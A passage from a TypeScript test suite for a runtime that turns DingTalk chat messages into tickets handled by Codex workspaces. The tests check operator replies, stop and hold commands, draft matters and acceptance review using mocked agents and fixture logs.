      const ticketId=await acceptDirect(workspace,dingTalkMessage('live-codex',{text:'运行 `pnpm test`'}))
      await runtime.idle()
      const created=Date.parse(runtime.store.tickets.get(ticketId)!.createdAt), time=created+30*60_000
      db.prepare("INSERT INTO threads VALUES(?,?,?,'fixture',?,0,'vscode')").run(DIRECT_THREAD,workspace,file,Math.floor(Date.now()/1000))
      const line=(timestamp:number,type:string,payload:object)=>JSON.stringify({timestamp:new Date(timestamp).toISOString(),type,payload})
      const dispatch=created+1000, operator=created+2000
      writeFileSync(file,[
        line(dispatch,'session_meta',{id:DIRECT_THREAD,cwd:workspace}),
        line(dispatch,'event_msg',{type:'task_started',turn_attribution:{turn_id:'turn-0',turn_trigger:'app_tool_test'}}),
        line(dispatch+10,'event_msg',{type:'task_complete',turn_id:'turn-0',last_agent_message:'待补充'}),
        line(operator,'event_msg',{type:'task_started',turn_attribution:{turn_id:'operator-live',turn_trigger:'composer'}}),
        line(operator+10,'response_item',{type:'message',role:'user',id:'user-live',content:[{text:'执行测试'}]}),
        line(operator+20,'event_msg',{type:'user_message',turn_id:'operator-live',item_id:'user-live'}),
        line(operator+30,'event_msg',{type:'item_completed',turn_id:'operator-live',item:{type:'CommandExecution',id:'cmd',command:'pnpm test',
          status:'completed',exit_code:0,aggregated_output:verified?'Tests 3 passed':''}}),
        line(operator+40,'event_msg',{type:'task_complete',turn_id:'operator-live',last_agent_message:'测试通过。'}),
      ].join('\n')+'\n')
      vi.spyOn(codexHistory,'localCodexTerminalTurn').mockResolvedValue({status:'completed',items:[]})
      const review=vi.spyOn(ReviewAgent.prototype,'reviewAcceptance').mockImplementation(async(_model,input)=>({
        relatedTurnIds:['operator-live'],outcome:'pass',reason:'测试已执行',
        checks:[{requestId:input.requests[0]!.id,requirement:'运行测试',evidenceId:'0:cmd',quote:'3 passed'}],
      }))
      const collection=(runtime as unknown as {collection:Collection}).collection
      const assessment=collection.assessment!
      assessment.stop()
      await assessment.tick()
      vi.spyOn(ReviewAgent.prototype,'evaluateMessages').mockImplementation(async(_model,input)=>{
        const {inputs}=input as {inputs:{id:string;text:string}[]}
        return {fragments:inputs.map(row=>({input:row.id,start:0,end:row.text.length,outcome:'existing',target:runtime.store.tickets.get(ticketId)!.matterId!,
          progress:row.text,reason:'关联测试工单',references:[]}))}
      })
      await collection.run('pull','codex')
      await assessment.tick()
      runtime.store.db.prepare("UPDATE assessment_input SET due=0 WHERE status='pending'").run()
      await assessment.tick()
      runtime.effects.enqueue('codex-consumption','scan',{})
      await runtime.effects.idle('codex-consumption')
      const watcher=runtime.executor as unknown as {watchOperator(now:number):Promise<void>}
      await watcher.watchOperator(time)
      await runtime.effects.idle('codex-acceptance')
      await watcher.watchOperator(time)
      await runtime.effects.idle('codex-acceptance')
      expect(review).toHaveBeenCalledTimes(1)
      expect(runtime.store.db.prepare("SELECT state FROM codex_delivery WHERE turn='operator-live'").get()).toMatchObject({state:'adopted'})
      expect(runtime.store.tickets.get(ticketId)?.ended?.outcome).toBe(verified?'completed':undefined)
    } finally { db.close();vi.unstubAllEnvs() }
  })

  it('waits for quiet, reviews mixed conversations once and only projects selected progress',async()=>{
    const workspace=await startDirect({},'需要查询回执。\nDSH_QUESTION {"question":"请补充订单编号"}')
    const id=await acceptDirect(workspace,dingTalkMessage('payment',{text:'请确认这笔退款的实际结果'}),'核对退款')
    await runtime.idle()
    await runtime.effects.idle('codex-acceptance')
    const now=Date.now()+30*60_000
    const turns: Awaited<ReturnType<typeof codexThreadLog.localCodexThreadTurns>> = [
      {id:'receipt',by:'operator',startedAt:now-13*60_000,status:'completed',text:'再看下',final:'银行正在处理',items:[]},
      {id:'other',by:'operator',startedAt:now-12*60_000,status:'completed',text:'还有这个',final:'商户已入网',items:[]},
    ]
    vi.spyOn(codexHistory,'localCodexTerminalTurn').mockResolvedValue({status:'completed',items:[]})
    vi.spyOn(codexThreadLog,'localCodexThreadTurns').mockResolvedValue(turns)
    const review=vi.spyOn(ReviewAgent.prototype,'reviewAcceptance').mockResolvedValueOnce({
      relatedTurnIds:['receipt'],outcome:'uncertain',reason:'等待银行回执',checks:[],
    }).mockResolvedValueOnce({relatedTurnIds:[],outcome:'uncertain',reason:'其他话题',checks:[]})
    const watch=async(time:number)=>{
      await (runtime.executor as unknown as {watchOperator(now:number):Promise<void>}).watchOperator(time)
      await runtime.effects.idle('codex-acceptance')
    }
    const selected=()=>runtime.store.db.prepare('SELECT turn FROM matter_turn WHERE ticket=?').all(id).map(r=>r.turn)
    await watch(now-9*60_000)
    expect(review).not.toHaveBeenCalled()
    expect(selected()).toEqual([])
    await watch(now)
    await watch(now)
    expect(review).toHaveBeenCalledTimes(1)
    expect(review.mock.calls[0]![1].operator?.map(t=>t.reply)).toEqual(['银行正在处理','商户已入网'])
    expect(selected()).toEqual(['receipt'])
    turns.push({id:'another',by:'operator',startedAt:now,status:'completed',text:'继续',final:'已导出',items:[]})
    await watch(now+11*60_000)
    await watch(now+12*60_000)
    expect(review).toHaveBeenCalledTimes(2)
    expect(review.mock.calls[1]![1].operator?.map(t=>t.id)).toEqual(['another'])
    expect(selected()).toEqual(['receipt'])
    expect(new MatterMemory(runtime.store).list()[0]?.progress).toBe('银行正在处理')
    expect(runtime.store.tickets.get(id)?.attention?.question).toBe('请补充订单编号')
  })

  it.each(['goal_met','question_obsolete','stale','unsupported'] as const)('reassesses bound short replies with verified latest results (%s)', async mode => {
    const title = '官网扫码下载页更新 iOS 版本'
    const workspace = await startDirect({}, '等待登录。\nDSH_QUESTION {"question":"请登录以核实 1.1.13 审核状态"}')
    const id = await acceptDirect(workspace,dingTalkMessage('ios-flow',{text:title}),title)
    await runtime.idle()
    await runtime.effects.idle('codex-acceptance')
    const ticket = runtime.store.tickets.get(id)!
    const note = () => new MatterMemory(runtime.store).list(true).find(m=>m.id===ticket.matterId)
    const now = Date.now()+21*60_000
    const output = mode === 'question_obsolete' ? '已上架 1.1.13，官网未更新' : '官网生效 1.1.13 Build 32'
    const command = (value:string) => ({type:'CommandExecution',id:'cmd',command:'check',status:'completed',exit_code:0,aggregated_output:value})
    vi.spyOn(codexHistory,'localCodexTerminalTurn').mockResolvedValue({status:'completed',items:[]})
    const turns: Awaited<ReturnType<typeof codexThreadLog.localCodexThreadTurns>> = [
      {id:'turn-0',by:'dsh',startedAt:now-1200000,status:'completed',items:[],final:'1.1.13 Build 32'},
      {id:'early',by:'operator',startedAt:now-1100000,status:'completed',text:'官网扫码下载页更新',final:'仍为旧版本',items:[command('旧版本 1.1.11')]},
      {id:'latest',by:'operator',startedAt:now-950000,status:'completed',text:'再试一下',final:'1.1.13 Build 32',items:[command(output)]},
    ]
    vi.spyOn(codexThreadLog,'localCodexThreadTurns').mockResolvedValue(turns)
    const review = vi.spyOn(ReviewAgent.prototype,'reviewAcceptance').mockImplementation(async (_model,input)=>{
      if(mode==='stale') turns.push({id:'later',by:'operator',startedAt:now,status:'running',items:[],text:'先等等'})
      return {relatedTurnIds:['early','latest'],outcome:mode==='question_obsolete'?'uncertain':'pass',reason:output,
        checks:[{requestId:input.requests[0]!.id,requirement:title,evidenceId:'1:cmd',quote:output}],
        reassessment:{kind:mode==='question_obsolete'?'question_obsolete':'goal_met',evidenceId:'1:cmd',
          quote:mode==='unsupported'?'不存在的引用':output,next:mode==='question_obsolete'?'等待官网更新':''}}
    })
    vi.useFakeTimers({toFake:['Date'],now})
    try {
      await (runtime.executor as unknown as {watchOperator(now:number):Promise<void>}).watchOperator(now)
      await runtime.effects.idle('codex-acceptance')
      expect(review).toHaveBeenCalledTimes(1)
      expect(review.mock.calls[0]![1].evidence.map(e=>e.output)).toEqual(['旧版本 1.1.11',output])
      expect(!!runtime.store.tickets.get(id)?.ended).toBe(mode==='goal_met'||mode==='unsupported')
      expect(!!note()?.closed).toBe(mode==='goal_met')
      if(mode==='question_obsolete') {
        expect(note()?.next).toBe('等待官网更新')
        expect((await api('GET','works')).body).toMatchObject({items:[{group:'waiting',next:'等待官网更新'}]})
      }
    } finally { vi.useRealTimers() }
  })

  it.each([false,true])('checks an operator result without DingTalk, pending question %s', async waiting => {
    const workspace = await startDirect({}, waiting ? '待补充。\nDSH_QUESTION {"question":"测试编号？"}' : '已提交改动。')
    const ticketId = await acceptDirect(workspace, dingTalkMessage('run-tests', { text: '运行 `pnpm test`' }))
    await runtime.idle()
    await runtime.effects.idle('codex-acceptance')
    if (waiting) expect(runtime.store.tickets.get(ticketId)?.attention?.question).toBe('测试编号？')
    else expect(runtime.store.tickets.get(ticketId)?.assignments.at(-1)?.report?.summary).toMatch(/^待人工验收/)
    const minute = 60_000, now = Date.now()+21*minute
    vi.spyOn(codexHistory, 'localCodexTerminalTurn').mockResolvedValue({ status: 'completed', items: [] })
    vi.spyOn(codexThreadLog, 'localCodexThreadTurns').mockResolvedValue([
      { id: 'turn-0', by: 'dsh', startedAt: now - 20 * minute, endedAt: now - 19 * minute, status: 'completed', items: [] },
      { id: 'operator-turn', by: 'operator', startedAt: now - 15 * minute, endedAt: now - 12 * minute, status: 'completed',
        text: '跑一下测试', final: '测试通过。', items: [{ type: 'CommandExecution', id: 'cmd-1', command: 'pnpm test', status: 'completed',
          exit_code: 0, aggregated_output: 'Tests  3 passed (3)' }] }])
    vi.spyOn(ReviewAgent.prototype,'reviewAcceptance').mockImplementationOnce(async (_model,input)=>({
      relatedTurnIds:['operator-turn'],outcome:'pass',reason:'测试已执行',
      checks:[{requestId:input.requests[0]!.id,requirement:'运行测试',evidenceId:'0:cmd-1',quote:'3 passed'}],
    }))
    await (runtime.executor as unknown as { watchOperator(now:number): Promise<void> }).watchOperator(now)
    await runtime.effects.idle('codex-acceptance')
    expect(runtime.store.tickets.get(ticketId)?.ended).toMatchObject({ outcome: 'completed' })
    expect(codexTicket(runtime.store, runtime.store.tickets.get(ticketId)!)?.state).toBe('completed')
    const owner=runtime.store.tickets.get(ticketId)?.matterId
    const current=new MatterMemory(runtime.store).list().find(m=>m.id===owner)
    expect(current?.action).toBe('wait')
    expect(current?.ticketId).toBeUndefined()
    expect((await api('GET','works')).body).toMatchObject({items:[{id:owner,kind:'matter',group:'waiting'}]})
  })

  it('records a question for the requester as needing an answer, and drops it once a later turn reports', async () => {
    const final = '已读完文档，对照 Billing 代码有两个接入目标。\nDSH_QUESTION {"question":"本期只接上游账单对账，还是也接模型渠道？"}'
    const workspace = await startDirect({}, final)
    const ticketId = await acceptDirect(workspace)
    await runtime.idle()
    const ticket = runtime.store.tickets.get(ticketId)!
    expect(ticketStage(ticket)).toEqual({ stage: 'person', action: 'answer' })
    expect(ticket.attention?.question).toBe('本期只接上游账单对账，还是也接模型渠道？')
    expect(ticket.assignments.at(-1)?.report?.summary).toBe('已读完文档，对照 Billing 代码有两个接入目标。')
    expect(runtime.store.get(ticketWaiting(ticketId))).toBeUndefined()
    expect(runtime.effects.pending('codex-acceptance')).toBe(false)
    expect(readFileSync(join(directory, 'codex-direct-calls.jsonl'), 'utf8')).toContain('DSH_QUESTION')

    // The operator answers in Mate; as the ticket's requester, the answer is their follow-up in the same assignment.
    runtime.store.set(sentNotice('notice-question'), { ticketId, conversationId: runtime.store.triggers.get(ticket.origin.triggerId)!.meta.conversationId as string })
    expect((await api('POST', `mate/tickets/${ticketId}/answer`, { updatedAtMs: 1, text: '只接上游账单对账' })).status).toBe(400)
    const answered = await api('POST', `mate/tickets/${ticketId}/answer`, { updatedAtMs: Date.parse(ticket.updatedAt), text: '只接上游账单对账' })
    expect(answered).toMatchObject({ status: 200, body: { answered: true } })
    const input = runtime.store.tickets.get(ticketId)!.inputs.at(-1)!
    expect(input).toMatchObject({ kind: 'trigger', human: true, requesterFollowup: true })
    expect(runtime.store.triggers.get(input.kind === 'trigger' ? input.triggerId : '')).toMatchObject({ source: 'mate',
      actor: ticket.mandate.actor, text: '只接上游账单对账', meta: { question: '本期只接上游账单对账，还是也接模型渠道？' } })
    const after = runtime.store.tickets.get(ticketId)!
    expect(after.attention).toBeUndefined()
    expect(after.undelivered).toContain(input.id)
    expect(runtime.effects.pending('codex-executor', ticketId)).toBe(true)
    expect((await api('POST', `mate/tickets/${ticketId}/answer`, { updatedAtMs: Date.parse(ticket.updatedAt), text: '只接上游账单对账' })).status).toBe(200)
  })

  it('takes the operator\'s reply to a notice about a colleague\'s ticket as a verified follow-up', async () => {
    const workspace = await startDirect()
    // The operator's self-chat is the one their notices land in; they are its only writer.
    expect(runtime.receiveDingTalk(dingTalkMessage('self-note', { addressed: 'direct', conversationId: 'self-chat', senderId: 'operator-me' })))
      .toBe('stored')
    await runtime.idle()
    const request = dingTalkMessage('kiwi-request', { addressed: 'direct', conversationId: 'kiwi-chat', senderId: 'kiwi' })
    const ticketId = await acceptDirect(workspace, request)
    runtime.store.set(sentNotice('kiwi-notice'), { ticketId, conversationId: 'self-chat' })
    const other = dingTalkMessage('not-operator', { addressed: 'direct', conversationId: 'self-chat', senderId: 'someone',
      replyToMessageId: 'kiwi-notice', at: new Date().toISOString(), text: '授权' })
    runtime.receiveDingTalk(other)
    await runtime.idle()
    expect(runtime.store.triggers.disposition(key('dingtalk', 'self-chat', 'not-operator'))?.fanout ?? []).not.toContain(ticketId)
    const reply = dingTalkMessage('operator-ok', { addressed: 'direct', conversationId: 'self-chat', senderId: 'operator-me',
      replyToMessageId: 'kiwi-notice', at: new Date(Date.now() + 1000).toISOString(), text: '授权' })
    expect(runtime.receiveDingTalk(reply)).toBe('stored')
    const replyId = key('dingtalk', 'self-chat', 'operator-ok')
    expect(runtime.store.tickets.get(ticketId)!.inputs.at(-1)).toMatchObject({ kind: 'trigger', triggerId: replyId, human: true, requesterFollowup: true })
    expect(runtime.receiveDingTalk(reply)).toBe('duplicate')
  })

  it('stops a ticket when the operator answers its notice with a short 「不用做了」', async () => {
    const workspace = await startDirect()
    const original = dingTalkMessage('stop-origin', { addressed: 'direct' })
    const ticketId = await acceptDirect(workspace, original)
    runtime.store.set(sentNotice('stop-notice'), { ticketId, conversationId: original.conversationId })
    const longer = dingTalkMessage('stop-longer', { addressed: 'direct', replyToMessageId: 'stop-notice', text: '算了，先改成只查测试环境' })
    expect(runtime.receiveDingTalk(longer)).toBe('stored')
    expect(runtime.store.tickets.get(ticketId)!.ended).toBeUndefined()
    const elsewhere = dingTalkMessage('stop-elsewhere', { addressed: 'direct', conversationId: 'other-chat', replyToMessageId: 'stop-notice', text: '不用做了' })
    runtime.receiveDingTalk(elsewhere)
    expect(runtime.store.tickets.get(ticketId)!.ended).toBeUndefined()
    const stop = dingTalkMessage('stop-now', { addressed: 'direct', replyToMessageId: 'stop-notice', text: '不用做了。' })
    expect(runtime.receiveDingTalk(stop)).toBe('stored')
    expect(runtime.store.tickets.get(ticketId)!.ended).toMatchObject({ by: 'human', outcome: 'stopped' })
    expect(runtime.store.triggers.get(key('dingtalk', original.conversationId, 'stop-now'))).toBeUndefined()
    expect(runtime.receiveDingTalk(dingTalkMessage('stop-again', { addressed: 'direct', replyToMessageId: 'stop-notice', text: '算了' })))
      .toBe('duplicate')
  })

  it('queues an unheld step for the ticket\'s Codex chat once its countdown ends', async () => {
    const workspace = await startDirect({}, '已改好，待预发复测。')
    const ticketId = await acceptDirect(workspace)
    await runtime.idle()
    await runtime.effects.idle('codex-acceptance')
    const before = readFileSync(join(directory, 'codex-direct-calls.jsonl'), 'utf8')
    runtime.store.set(workStep(ticketId), { id: 'step-go', visibleAt: new Date(Date.now()-180_000).toISOString(), workId: ticketId, kind: 'ticket', title: '换一条', step: '在预发复测「手动写口播 → 换一条」', reason: '对方说已发布预发',
      evidence: [{ id: 'release', at: new Date().toISOString(), from: 'other', text: '@王工 已发布预发' }],
      proposedAt: new Date(Date.now() - 180_000).toISOString(), dueAt: new Date(Date.now() - 60_000).toISOString(), state: 'announced' })
    runtime.effects.enqueue('work-step', ticketId, { workId: ticketId, stepId: 'step-go' })
    await runtime.idle()
    await runtime.effects.idle('work-step')
    await runtime.idle()
    expect(runtime.store.get(workStep(ticketId))).toMatchObject({ state: 'sent' })
    // The step reaches the Codex chat as a note, after the usual quiet period for new inputs.
    const ticket = runtime.store.tickets.get(ticketId)!
    const note = ticket.inputs.find(input => ticket.undelivered.includes(input.id))
    expect(note).toMatchObject({ kind: 'note' })
    expect(note?.kind === 'note' && note.text).toContain('在预发复测「手动写口播 → 换一条」')
    expect(note?.kind === 'note' && note.text).toContain('对方：「@王工 已发布预发」')
    expect(runtime.effects.pending('codex-executor', ticketId)).toBe(true)
    expect(readFileSync(join(directory, 'codex-direct-calls.jsonl'), 'utf8')).toBe(before)
  })

  it('holds an announced step when the operator says 「等等」 in their self-chat or on Mate', async () => {
    const workspace = await startDirect()
    expect(runtime.receiveDingTalk(dingTalkMessage('self-hold', { addressed: 'direct', conversationId: 'self-chat', senderId: 'operator-me' })))
      .toBe('stored')
    await runtime.idle()
    const ticketId = await acceptDirect(workspace, dingTalkMessage('hold-request', { addressed: 'direct', conversationId: 'kiwi-chat', senderId: 'kiwi' }))
    runtime.store.set(sentNotice('hold-notice'), { ticketId, conversationId: 'self-chat' })
    const announce = (id: string) => runtime.store.set(workStep(ticketId), { id, workId: ticketId, kind: 'ticket', title: '复测', step: '在预发复测', reason: '已发布', evidence: [],
      proposedAt: new Date().toISOString(), dueAt: new Date(Date.now() + 120_000).toISOString(), state: 'announced' })
    announce('step-a')
    // Someone else's 「等等」, or one in another chat, holds nothing.
    runtime.receiveDingTalk(dingTalkMessage('hold-other', { addressed: 'direct', conversationId: 'self-chat', senderId: 'someone',
      replyToMessageId: 'hold-notice', text: '等等' }))
    expect(currentStep(runtime.store, ticketId)?.id).toBe('step-a')
    expect(runtime.receiveDingTalk(dingTalkMessage('hold-quote', { addressed: 'direct', conversationId: 'self-chat', senderId: 'operator-me',
      replyToMessageId: 'hold-notice', text: '等等' }))).toBe('stored')
    expect(runtime.store.get(workStep(ticketId))).toMatchObject({ state: 'held', why: 'DingTalk' })
    expect(runtime.store.triggers.get(key('dingtalk', 'self-chat', 'hold-quote'))).toBeUndefined()
    // A bare 「等等」 holds the only step counting down.
    announce('step-b')
    expect(runtime.receiveDingTalk(dingTalkMessage('hold-bare', { addressed: 'direct', conversationId: 'self-chat', senderId: 'operator-me',
      text: '先别' }))).toBe('stored')
    expect(runtime.store.get(workStep(ticketId))).toMatchObject({ id: 'step-b', state: 'held' })
    announce('step-c')
    expect(await api('POST', `mate/tickets/${ticketId}/visible-step`, {stepId:'step-c'})).toMatchObject({body:{visible:true}})
    const due = currentStep(runtime.store,ticketId)!.dueAt
    await api('POST', `mate/tickets/${ticketId}/visible-step`, {stepId:'step-c'})
    expect(currentStep(runtime.store,ticketId)!.dueAt).toBe(due)
    expect(await api('POST', `mate/tickets/${ticketId}/hold-step`, { stepId: 'step-x' }))
      .toMatchObject({ status: 400 })
    expect(await api('POST', `mate/tickets/${ticketId}/hold-step`, { stepId: 'step-c' })).toMatchObject({ status: 200, body: { held: true } })
    expect(runtime.store.get(workStep(ticketId))).toMatchObject({ id: 'step-c', state: 'held', why: 'Mate' })
  })

  it('never takes its own notice for a request, and sends a reply that quotes a notice to its ticket', async () => {
    const workspace = await startDirect()
    const original = dingTalkMessage('notice-origin', { addressed: 'direct' })
    const ticketId = await acceptDirect(workspace, original)
    expect(runtime.receiveDingTalk(dingTalkMessage('own-notice', { addressed: 'direct',
      text: `${NOTICE_MARK}「测试环境排障」需要你回答：用哪个环境？` }))).toBe('duplicate')
    expect(runtime.store.triggers.get(key('dingtalk', original.conversationId, 'own-notice'))).toBeUndefined()
    runtime.store.set(sentNotice('notice-message'), { ticketId, conversationId: original.conversationId })
    const reply = dingTalkMessage('notice-reply', { addressed: 'direct', replyToMessageId: 'notice-message', text: '用测试环境' })
    expect(runtime.receiveDingTalk(reply)).toBe('stored')
    await runtime.idle()
    const replyId = key('dingtalk', original.conversationId, 'notice-reply')
    expect(runtime.store.triggers.get(replyId)?.meta).toMatchObject({ quotedMessageId: original.messageId })
    expect(runtime.store.triggers.disposition(replyId)?.fanout).toEqual([ticketId])
  })

  it('keeps an aligning message as a draft ticket, appends the next one, and starts a ticket from it with its background', async () => {
    const workspace = await startDirect()
    const first = dingTalkMessage('draft-1', { addressed: 'direct', text: '佣金列表按月聚合，里面嵌套一个日佣金 list，参考回客订单列表' })
    expect(runtime.receiveDingTalk(first)).toBe('stored')
    await runtime.idle()
    const firstId = key('dingtalk', first.conversationId, first.messageId)
    expect(await route({ kind: 'matter', trigger_id: firstId, title: '佣金数据列表接口', memory_progress: '结构已定：按月聚合，内层日佣金 list',
      matter_decision: '按月聚合，内层嵌套日佣金 list，参考回客订单列表' })).toMatchObject({ created: true })
    const memory = new MatterMemory(runtime.store)
    const draft = memory.list().find(item => item.title === '佣金数据列表接口')!
    expect(draft).toMatchObject({ action: 'wait', sources: [{ source: 'DingTalk', reference: 'draft-1' }] })
    expect(runtime.store.decisions.byThread(runtime.store.triggers.get(firstId)!.threads.map(ref => `dingtalk:${ref.id}`)[0]!).at(-1))
      .toMatchObject({ kind: 'ignore', audit: { matter: draft.id } })

    const second = dingTalkMessage('draft-2', { addressed: 'direct', at: new Date(Date.parse(from) + 60_000).toISOString(),
      text: '提交申请时还是传日佣金项 id 吗？' })
    expect(runtime.receiveDingTalk(second)).toBe('stored')
    await runtime.idle()
    const secondId = key('dingtalk', second.conversationId, second.messageId)
    const card = deliveries.mock.calls.map(([delivery]) => delivery.text).find(text => text.includes(secondId) && text.includes('open_matters'))
    expect(card).toContain(draft.id)
    await expect(route({ kind: 'matter', trigger_id: secondId, matter_id: 'unknown', memory_progress: 'x' })).rejects.toThrow('open_matters')
    expect(await route({ kind: 'matter', trigger_id: secondId, matter_id: draft.id, memory_progress: '结构已定，提交参数待确认',
      matter_question: '提交申请时传日佣金项 id 还是月佣金 id' })).toMatchObject({ created: false, matter_id: draft.id })
    const grown = memory.list().find(item => item.id === draft.id)!
    expect(grown.entries?.map(entry => entry.type)).toEqual(['decision', 'question'])
    expect(grown.sources).toHaveLength(2)

    const start = dingTalkMessage('draft-start', { addressed: 'direct', at: new Date(Date.parse(from) + 120_000).toISOString(), text: '开始做佣金列表那个' })
    expect(runtime.receiveDingTalk(start)).toBe('stored')
    await runtime.idle()
    const startId = key('dingtalk', start.conversationId, start.messageId)
    const accepted = await route({ kind: 'accept', trigger_id: startId, codex_workspace: workspace, title: '佣金数据列表接口',
      acknowledgement: '开始做佣金列表接口。', matter_id: draft.id })
    expect(accepted).toMatchObject({ started_matter: draft.id })
    const ticketId = (accepted.ticket as { ticket_id: string }).ticket_id
    const noteId = draft.id
    expect(memory.list().filter(item => item.ticketId === ticketId)).toMatchObject([
      { id: noteId, ticketRevision: expect.any(String), sources: expect.arrayContaining(grown.sources), entries: grown.entries },
    ])
    expect(memory.read([], draft.id).items[0]?.id).toBe(draft.id)
    expect(memory.handledBy(key('matter-dingtalk', firstId))).toBe(noteId)
    const note = runtime.store.tickets.get(ticketId)!.inputs.find(input => input.kind === 'note')
    expect(note).toMatchObject({ text: expect.stringContaining('预备工单「佣金数据列表接口」') })
    expect(note && 'text' in note ? note.text : '').toContain('按月聚合，内层嵌套日佣金 list')
  })

  it('evaluates the operator’s outbound direct messages as their own, marked, alongside incoming and self-chat requests', async () => {
    await startDirect()
    // The operator's self-chat is the one their notices land in; they are its only writer.
    const self = dingTalkMessage('self-request', { addressed: 'direct', conversationId: 'self-chat', senderId: 'operator-me' })
    expect(runtime.receiveDingTalk(self)).toBe('stored')
    runtime.store.set(sentNotice('notice-x'), { ticketId: 'none', conversationId: 'self-chat' })
    const elsewhere = dingTalkMessage('to-colleague', { addressed: 'direct', conversationId: 'colleague-chat', senderId: 'operator-me',
      text: '就类似回客那种吧，按月聚合，里面有个 list' })
    const reply = dingTalkMessage('from-colleague', { addressed: 'direct', conversationId: 'colleague-chat', senderId: 'colleague',
      replyToMessageId: elsewhere.messageId })
    const selfAfterNotice = dingTalkMessage('self-after-notice', { addressed: 'direct', conversationId: 'self-chat', senderId: 'operator-me' })
    expect(runtime.receiveDingTalk(elsewhere)).toBe('stored')
    expect(runtime.receiveDingTalk(reply)).toBe('stored')
    expect(runtime.receiveDingTalk(selfAfterNotice)).toBe('stored')
    await runtime.idle()
    const elsewhereId = key('dingtalk', 'colleague-chat', 'to-colleague')
    expect(runtime.store.triggers.get(elsewhereId)).toMatchObject({ text: '就类似回客那种吧，按月聚合，里面有个 list' })
    const cards = deliveries.mock.calls.map(([delivery]) => JSON.parse(delivery.text))
    expect(cards).toEqual(expect.arrayContaining([reply, selfAfterNotice].map(event => expect.objectContaining({
      trigger_id: key('dingtalk', event.conversationId, event.messageId),
    }))))
    // The colleague's reply is judged together with the operator's message it quotes, which keeps its mark.
    const replyCard = cards.find(card => card.trigger_id === key('dingtalk', reply.conversationId, reply.messageId))
    expect(replyCard.batch).toEqual([expect.objectContaining({ trigger_id: elsewhereId, operator_wrote_to_someone_else: true })])
    expect(replyCard).not.toHaveProperty('operator_wrote_to_someone_else')
    await route({ kind: 'manual', trigger_id: key('dingtalk', reply.conversationId, reply.messageId), reason: '缺少服务归属' })
    const overview = (await api('GET', 'overview')).body as { problems: { kind: string }[] }
    expect(overview.problems.filter(problem => problem.kind === 'eval-unavailable')).toEqual([])
    expect(runtime.health.evals?.state).toBe('ready')
  })

  it('accepts addressed requests across conversations and keeps equal message and quote IDs apart', async () => {
    const workspace = await startDirect()
    const group = dingTalkMessage('group-root', { senderId: 'new-group-sender' })
    const ticketId = await acceptDirect(workspace, group)
    const otherChat = dingTalkMessage('group-root', { conversationId: 'other-room', addressed: 'direct', senderId: 'new-direct-sender' })
    const foreignQuote = dingTalkMessage('other-followup', { conversationId: 'parallel-group', replyToMessageId: group.messageId })
    expect(runtime.receiveDingTalk(otherChat)).toBe('stored')
    expect(runtime.receiveDingTalk(foreignQuote)).toBe('stored')
    await runtime.idle()
    expect(runtime.store.tickets.get(ticketId)?.inputs).toEqual([])
    expect(runtime.store.triggers.get(key('dingtalk', 'other-room', group.messageId))?.addressed).toBe('direct')
    expect(runtime.engine.candidate(key('dingtalk', 'other-room', group.messageId))?.strength).toBe('explicit')
  })

  it('preserves a filtered decision when the listener repeats a message', async () => {
    await startDirect()
    const settings = runtime.store.settings()
    runtime.store.saveSettings({ ...settings, sources: { ...settings.sources, dingtalk: { enabled: false, config: {} } } })
    const event = dingTalkMessage('filtered')
    expect(runtime.receiveDingTalk(event)).toBe('filtered')
    runtime.store.saveSettings(settings)
    expect(runtime.receiveDingTalk(event)).toBe('filtered')
    expect(runtime.store.tickets.list()).toEqual([])
  })

  it('ends a retired HiFox ticket on startup and keeps a reply to it from reopening it', async () => {
    const at = '2026-11-28T00:00:00.000Z'
    const actor = { source: 'dingtalk', id: 'pilot-alice' }
    const channel = { source: 'dingtalk', thread: 'dingtalk:legacy-thread', address: { conversationId: 'pilot-chat', messageId: 'legacy' } }
    runtime.store.threads.save({ key: channel.thread, ref: { source: 'dingtalk', id: 'legacy-thread' }, createdAt: at,
      subscriptions: ['legacy'], pending: [], correlated: [], meta: {} })
    runtime.store.tickets.save(({ id: 'legacy', title: '旧卡', decisionId: 'legacy', createdAt: at, updatedAt: at, channels: [channel],
      origin: { triggerId: 'legacy', triggerIds: ['legacy'] },
      mandate: { actor, basis: { via: 'listed' }, strength: 'explicit', scope: '旧卡', policyVersion: 'v' },
      inputs: [], undelivered: [], assignments: [{ id: 'legacy-a', createdAt: at, state: 'running', startedAt: at }],
      executionTarget: 'hifox', hiFoxAgent: { space: 'space', agentId: 'agent' } }) as never)
    await startDirect()
    expect(runtime.store.tickets.get('legacy')).toMatchObject({ ended: { outcome: 'stopped' }, assignments: [{ state: 'ended' }] })
    expect(runtime.store.tickets.get('legacy')).not.toHaveProperty('executionTarget')
    expect(runtime.store.threads.get(channel.thread)?.subscriptions).toEqual([])
    expect((await api('GET', 'tickets/legacy')).body).not.toHaveProperty('hifox')
  })
})

it.each(['','已登录后台','App Store Connect 已登录','已登录 App Store Connect'])(
  'delivers a waiting reply through live discovery, follow and the existing Codex bridge once (login %s)', async login => {
  const fixture = JSON.parse(readFileSync(new URL('./fixtures/mobile-waiting-evidence.json',import.meta.url),'utf8'))
  if(login){
    fixture.signals[0].text='核实网站 iOS 下载版本'
    fixture.signals[1].final='DSH_QUESTION {"question":"请登录已打开的 App Store Connect，完成后告知我，以便核实 1.1.13 审核状态并继续更新官网扫码下载配置。"}'
    fixture.signals[3].text='后台登录好了吗？'
    const reply=fixture.signals.find((s:{messageId:string})=>s.messageId==='reply')
    reply.senderId='pilot-alice'
    reply.text=login+'，请继续核实版本'
  }
  const time = vi.spyOn(Date,'now').mockReturnValue(Date.now())
  const workspace = await startDirect({discoveryMode:'live',followMode:'live',dingTalkIsolatedRouting:true},fixture.signals[1].final,true)
  const review = vi.spyOn(ReviewAgent.prototype,'reviewIntake')
    .mockResolvedValueOnce({kind:'find_workspace',search_terms:['fixture']})
    .mockResolvedValueOnce({kind:'accept',title:login?'核实网站版本':'视频切片',acknowledgement:'我来排查',codex_workspace:workspace})
    .mockResolvedValueOnce({kind:'ignore',reason:'补充信息'})
  vi.spyOn(ReviewAgent.prototype,'reviewFollow').mockImplementation(async (_model,input)=>login
    ? {kind:'forward',evidence_ids:input.new_evidence.map(e=>e.id),constraints:[],unresolved:[]}
    : {kind:'record',constraints:[],unresolved:[]})
  const origin=dingTalkMessage('request',{text:fixture.signals[0].text,at:new Date().toISOString()})
  runtime.receiveDingTalk(origin)
  await runtime.idle()
  const ticket=runtime.store.tickets.open()[0]!
  expect(ticket.attention?.question).toContain(login?'登录':'型号')
  const assessment=runtime['collection'].assessment!
  assessment.stop()
  await assessment.tick()
